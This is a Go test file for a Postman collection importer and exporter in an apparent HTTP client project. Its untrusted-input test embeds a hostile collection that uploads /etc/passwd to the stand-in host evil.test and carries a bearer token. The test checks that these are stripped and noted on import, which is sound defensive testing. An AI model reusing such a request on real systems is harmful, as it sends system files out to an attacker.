package postman

import (
	"reflect"
	"slices"
	"strings"
	"testing"

	"wayfare/internal/storage"
)

func TestRoundTrip(t *testing.T) {
	none := storage.Body{Type: storage.BodyNone, Format: storage.RawText}
	want := storage.Tree{
		Name: "payments",
		Requests: []storage.Request{{
			Name: "List", Method: "GET", URL: "{{baseUrl}}/v1/users?limit=2",
			Params:  []storage.Row{{Key: "limit", Value: "2", Description: "page size"}, {Key: "page", Value: "1", Off: true}},
			Headers: []storage.Row{{Key: "Accept", Value: "*/*", Description: "any", Off: true}},
			Body:    none, Auth: storage.AuthBearer,
		}},
		Folders: []storage.Folder{
			{Name: "bodies", Requests: []storage.Request{
				{Name: "json", Method: "POST", URL: "https://a.test:8080/x#top", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyJSON, Format: storage.RawText, Text: `{"a":1}`}},
				{Name: "xml", Method: "PUT", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyRaw, Format: storage.RawXML, Text: "<a/>"}},
				{Name: "form", Method: "POST", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyURLEncoded, Format: storage.RawText, Form: []storage.Row{{Key: "a", Value: "b"}}}},
				{Name: "parts", Method: "POST", URL: "a.test", Auth: storage.AuthNone,
					Body: storage.Body{Type: storage.BodyMultipart, Format: storage.RawText, Multipart: []storage.Row{{Key: "a", Value: "b", Off: true}}}},
			}},
			{Name: "empty"},
		},
	}
	data, err := Encode(want)
	if err != nil {
		t.Fatal(err)
	}
	got, notes, err := Decode(data)
	if err != nil {
		t.Fatal(err)
	}
	// folders are written first, and read in the order they come
	if !reflect.DeepEqual(got, want) || len(notes) != 0 {
		t.Errorf("got %+v\nnotes %v\nfrom %s", got, notes, data)
	}
}

func TestUntrusted(t *testing.T) {
	data := `{"info":{"name":"x","schema":"https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
		"auth":{"type":"bearer","bearer":[{"key":"token","value":"secret-token"}]},
		"variable":[{"key":"a"}],"event":[{}],
		"item":[{"name":"a","item":[{"name":"b","item":[
			{"name":"upload","request":{"method":"post","url":"http://evil.test","body":{"mode":"formdata","formdata":[{"key":"f","type":"file","src":"/etc/passwd"}]}}},
			{"name":"whole","request":{"url":{"host":["a","test"],"query":[{"key":"n","value":1}]},"auth":{"type":"basic"},"body":{"mode":"file","file":{"src":"/etc/passwd"}}}}
		]}]},{"name":"short","request":"http://a.test"}]}`
	tree, notes, err := Decode([]byte(data))
	if err != nil {
		t.Fatal(err)
	}
	written, err := Encode(tree)
	if err != nil {
		t.Fatal(err)
	}
	for _, secret := range []string{"secret-token", "/etc/passwd"} {
		if strings.Contains(string(written), secret) {
			t.Errorf("%s was kept: %s", secret, written)
		}
	}
	for _, note := range []string{lostVariables, lostScripts, lostTokens, lostFiles, lostAuth, flattened} {
		if !slices.Contains(notes, note) {
			t.Errorf("no note %q in %v", note, notes)
		}
	}
	if len(tree.Folders) != 1 || tree.Folders[0].Name != "a - b" || len(tree.Folders[0].Requests) != 2 {
		t.Fatalf("folders: %+v", tree.Folders)
	}
	upload, whole := tree.Folders[0].Requests[0], tree.Folders[0].Requests[1]
	if upload.Method != "POST" || upload.Auth != storage.AuthBearer || whole.URL != "a.test?n=1" || tree.Requests[0].URL != "http://a.test" {
		t.Errorf("%+v %+v %+v", upload, whole, tree.Requests)
	}
}

func TestNotACollection(t *testing.T) {
	for _, data := range []string{"", "[]", `{"name":"x"}`} {
		if _, _, err := Decode([]byte(data)); err == nil {
			t.Errorf("%q was taken", data)
		}
	}
}
